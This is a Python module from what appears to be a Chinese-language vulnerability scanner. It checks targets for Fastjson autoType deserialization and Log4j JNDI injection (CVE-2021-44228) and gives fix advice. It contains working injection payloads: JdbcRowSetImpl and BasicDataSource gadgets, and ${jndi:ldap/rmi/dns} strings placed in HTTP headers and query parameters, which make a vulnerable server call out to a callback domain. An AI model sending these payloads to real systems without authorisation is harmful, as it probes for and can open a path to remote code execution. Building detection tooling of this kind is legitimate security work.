"""反序列化漏洞检测POC
检测: Fastjson autoType, Log4j JNDI注入
(Shiro 检测已独立为 shiro_deserialization.py)
"""

from typing import Optional

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_CRITICAL, SEVERITY_HIGH


class DeserializationPOC(BasePOC):
    tags = ["deserialization", "java"]
    name = "反序列化/JNDI注入"
    severity = SEVERITY_CRITICAL
    category = "代码执行漏洞"

    # 常见JSON接口路径
    JSON_PATHS = [
        "api", "api/json", "api/v1", "rest", "json",
        "gateway", "service", "hook", "callback",
        "api/call", "jsonrpc",
    ]

    # Fastjson JNDI OOB payload（触发 RMI/LDAP 出站请求）
    FASTJSON_OOB_PAYLOADS = [
        ('{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"rmi://{oob_domain}/a","autoCommit":true}',
         "Fastjson JdbcRowSetImpl RMI"),
        ('{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://{oob_domain}/a","autoCommit":true}',
         "Fastjson JdbcRowSetImpl LDAP"),
        ('{"@type":"org.apache.commons.dbcp.BasicDataSource","driverClassLoader":{"@type":"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl","_bytecodes":["yv66vg=="],"_name":"a"},"driverClassName":"com.mysql.jdbc.Driver","url":"jdbc:mysql://{oob_domain}:3306/a"}',
         "Fastjson BasicDataSource MySQL"),
    ]

    async def check(self) -> Optional[bool]:
        found = False

        # 1) Fastjson 检测
        if await self._check_fastjson():
            found = True

        # 2) Log4j JNDI 注入检测（通过HTTP头注入）
        if await self._check_log4j():
            found = True

        # 3) Fastjson OOB 盲检测
        if not found and self.http.oob:
            if await self._check_fastjson_oob():
                found = True

        # 4) Log4j OOB 盲检测
        if not found and self.http.oob:
            if await self._check_log4j_oob():
                found = True

        return found if found else None

    # ── Fastjson ──────────────────────────────────────────────
    async def _check_fastjson(self):
        """通过错误回显检测Fastjson组件（autoType开启风险）"""
        fastjson_error_patterns = [
            "fastjson", "com.alibaba.fastjson",
            "autoType", "auto type", "autotype",
            "create instance error", "createInstance",
            "JSONException", "JSONParseError",
        ]

        payloads = [
            '{"@type":"java.lang.RuntimeException","x":"fastjson-test"}',
            '{"a":"\\x"}',
            '{"@type":"sun.misc.unsafe","x":"fastjson-test"}',
        ]

        for path in self.JSON_PATHS:
            url = self._build_url(path)
            for payload in payloads:
                resp = await self.http.post(
                    url,
                    data=payload,
                    headers={"Content-Type": "application/json"},
                )
                if not resp:
                    continue
                text = resp.get("text", "")
                for pat in fastjson_error_patterns:
                    if pat.lower() in text.lower():
                        self.logger.add_result(ScanResult(
                            module="漏洞扫描",
                            name="Fastjson 反序列化风险",
                            severity=SEVERITY_HIGH,
                            target=url,
                            detail=f"Fastjson JSON接口检测到组件特征，可能存在autoType反序列化漏洞",
                            evidence=f"Payload: {payload[:60]}...\n响应包含: {pat}",
                            solution="升级Fastjson至1.2.68+（开启autotype关闭或配置黑名单），或替换为Gson/Jackson"
                        ))
                        return True
        return False

    async def _check_fastjson_oob(self) -> bool:
        """Fastjson JNDI OOB 盲检测"""
        oob = self.http.oob
        token = oob.generate_token(prefix="fastjson")
        await oob.register(token, ttl=120)
        oob_domain = oob.get_dns_domain(token)
        self.logger.log(f"[Fastjson] OOB 盲检测: token={token}")

        for path in self.JSON_PATHS:
            url = self._build_url(path)
            for template, desc in self.FASTJSON_OOB_PAYLOADS:
                payload = template.format(oob_domain=oob_domain)
                try:
                    await self.http.post(
                        url,
                        data=payload,
                        headers={"Content-Type": "application/json"},
                        timeout=10,
                    )
                except Exception:
                    pass

        self.logger.log("[Fastjson] 等待 OOB 回调 (最多30s)...")
        entry = await oob.poll(token, timeout=30, interval=2)

        if entry and entry.hit_count > 0:
            records = entry.records
            sources = ", ".join(set(r.source_ip for r in records))
            protocols = ", ".join(set(r.protocol for r in records))
            self.logger.add_result(ScanResult(
                module="漏洞扫描",
                name="Fastjson 反序列化 RCE (OOB盲检测)",
                severity=SEVERITY_CRITICAL,
                target=self.target.url,
                detail="目标存在 Fastjson 反序列化 RCE 漏洞（OOB 反连确认）",
                evidence=(
                    f"OOB 收到来自 {sources} 的回调（协议: {protocols}），"
                    f"命中 {entry.hit_count} 次。Token: {token}\n"
                    f"说明目标 Fastjson autoType 开启，可触发 JNDI 注入。"
                ),
                solution="升级Fastjson至1.2.68+，关闭autoType，或替换为Gson/Jackson",
            ))
            return True
        return False

    # ── Log4j ────────────────────────────────────────────────
    async def _check_log4j(self):
        """通过HTTP头注入 ${jndi:...} 检测Log4j JNDI注入（错误回显模式）"""
        inject_headers = {
            "User-Agent": "${jndi:ldap://127.0.0.1:1389/a}",
            "X-Api-Version": "${jndi:ldap://127.0.0.1:1389/a}",
            "X-Forwarded-For": "${jndi:ldap://127.0.0.1:1389/a}",
            "Referer": "${jndi:ldap://127.0.0.1:1389/a}",
            "X-Requested-With": "${jndi:ldap://127.0.0.1:1389/a}",
        }

        jndi_error_patterns = [
            "jndi", "javax.naming", "NamingException",
            "ldap", "LDAP", "InitialContext",
            "Connection refused", "connection refused",
        ]

        for header_name, header_value in inject_headers.items():
            headers = {header_name: header_value}
            resp = await self.http.get(self.target.url, headers=headers)
            if not resp:
                continue
            text = resp.get("text", "")
            for pat in jndi_error_patterns:
                if pat.lower() in text.lower():
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描",
                        name="Log4j JNDI注入 (CVE-2021-44228)",
                        severity=SEVERITY_CRITICAL,
                        target=self.target.url,
                        detail=f"HTTP头 {header_name} 检测到JNDI注入payload，Log4j可能解析了该字符串",
                        evidence=f"Header: {header_name} = {header_value}\n响应包含异常: {pat}",
                        solution="升级Log4j至2.17.0+，或设置 log4j2.formatMsgNoLookups=true"
                    ))
                    return True

        resp = await self.http.get(
            f"{self.target.url}?q=${{jndi:ldap://127.0.0.1:1389/a}}",
        )
        if resp:
            text = resp.get("text", "")
            for pat in jndi_error_patterns:
                if pat.lower() in text.lower():
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描",
                        name="Log4j JNDI注入 (CVE-2021-44228)",
                        severity=SEVERITY_CRITICAL,
                        target=self.target.url,
                        detail="GET参数检测到JNDI注入payload，Log4j可能解析了该字符串",
                        evidence=f"参数 q=${{jndi:ldap://127.0.0.1:1389/a}}\n响应包含异常: {pat}",
                        solution="升级Log4j至2.17.0+"
                    ))
                    return True

        return False

    async def _check_log4j_oob(self) -> bool:
        """Log4j JNDI OOB 盲检测（HTTP头注入触发 DNS/HTTP 回调）"""
        oob = self.http.oob
        token = oob.generate_token(prefix="log4j")
        await oob.register(token, ttl=120)
        oob_url = oob.get_http_url(token)
        oob_domain = oob.get_dns_domain(token)
        self.logger.log(f"[Log4j] OOB 盲检测: token={token}")

        # JNDI 注入 payload
        jndi_payloads = [
            f"${{jndi:ldap://{oob_domain}/a}}",
            f"${{jndi:dns://{oob_domain}/a}}",
            f"${{jndi:rmi://{oob_domain}/a}}",
        ]

        inject_headers = ["User-Agent", "X-Api-Version", "X-Forwarded-For", "Referer"]

        for payload in jndi_payloads:
            for header_name in inject_headers:
                try:
                    await self.http.get(
                        self.target.url,
                        headers={header_name: payload},
                        timeout=10,
                    )
                except Exception:
                    pass
            # GET 参数
            try:
                await self.http.get(
                    f"{self.target.url}?q={payload}",
                    timeout=10,
                )
            except Exception:
                pass

        self.logger.log("[Log4j] 等待 OOB 回调 (最多30s)...")
        entry = await oob.poll(token, timeout=30, interval=2)

        if entry and entry.hit_count > 0:
            records = entry.records
            sources = ", ".join(set(r.source_ip for r in records))
            protocols = ", ".join(set(r.protocol for r in records))
            self.logger.add_result(ScanResult(
                module="漏洞扫描",
                name="Log4j JNDI注入 RCE (CVE-2021-44228, OOB盲检测)",
                severity=SEVERITY_CRITICAL,
                target=self.target.url,
                detail="目标存在 Log4j JNDI 注入漏洞（OOB 反连确认）",
                evidence=(
                    f"OOB 收到来自 {sources} 的回调（协议: {protocols}），"
                    f"命中 {entry.hit_count} 次。Token: {token}\n"
                    f"说明目标 Log4j 解析了 JNDI 注入字符串并发起外部请求。"
                ),
                solution="升级Log4j至2.17.0+，或设置 log4j2.formatMsgNoLookups=true",
            ))
            return True
        return False